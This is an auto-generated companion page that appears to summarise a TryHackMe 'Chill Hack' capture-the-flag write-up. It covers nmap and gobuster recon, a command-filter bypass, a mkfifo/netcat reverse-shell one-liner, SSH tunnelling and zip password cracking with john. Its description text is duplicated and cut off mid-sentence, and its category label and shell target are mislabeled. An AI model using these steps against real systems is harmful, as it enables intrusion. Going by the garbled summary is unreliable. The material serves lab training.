# Chill Hack

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8D1A9C8F85171FED`
> Repository: munazzir/Tryhackme-Writeup
> Original path: Chill-Hack.md
> Source: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/Chill-Hack.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

write-up or Tryhackme room chill hack Difficulty Level - Easy Start with Nmap Scan we can see FTP anonymous login available, log into FTP and get the files available then as usual run gobuster on websile We can find directory name "/secret" when we go to that end point it let us run command in it, but some commands are filtered, we need to bypass filter. you can find the methods to bypass filter in here. after you find the method you can easily get reverse shell, i used this bypass and comand to get shell. after we got shell we need to move to more stable shell, type below command accocding to list python3 -c 'import pty; pty.spawn("/bin/bash")' export TERM=xterm "CTRL + Z" it will suspend (don't worry) stty raw -echo; fg Now we have more stable shell. once we get first thing to do is checking all available file for any configured information or clues. when we go through all documents we

## Concept

write-up or Tryhackme room chill hack Difficulty Level - Easy Start with Nmap Scan we can see FTP anonymous login available, log into FTP and get the files available then as usual run gobuster on websile We can find directory name "/secret" when we go to that end point it let us run command in it, but some commands are filtered, we need to bypass filter. you can find the methods to bypass filter in here. after you find the method you can easily get reverse shell, i used this bypass and comand to get shell. after we got shell we need to move to more stable shell, type below command accocding to list python3 -c 'import pty; pty.spawn("/bin/bash")' export TERM=xterm "CTRL + Z" it will suspend (don't worry) stty raw -echo; fg Now we have more stable shell. once we get first thing to do is checking all available file for any configured information or clues. when we go through all documents we

## Objective

Reproduce the documented solution for Chill Hack and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, gobuster, netcat, python, file, steghide, john, docker

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
nmap -A -oN initial {target_ip}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
"r"m /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {target_ip} 1234 >/tmp/f

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
SSH -L 9001:127.0.0.1:9001 -i id_rsa appar@{target_ip}
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
$ zip2john backup.zip > hash

$ john --wordlist=/opt/rockyou.txt hash

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
echo "ENCODED PASSWORD" | base64 -d
```

## Source

- Repository: `munazzir/Tryhackme-Writeup`
- Path: `Chill-Hack.md`
- Commit: `f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e`
- URL: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/Chill-Hack.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
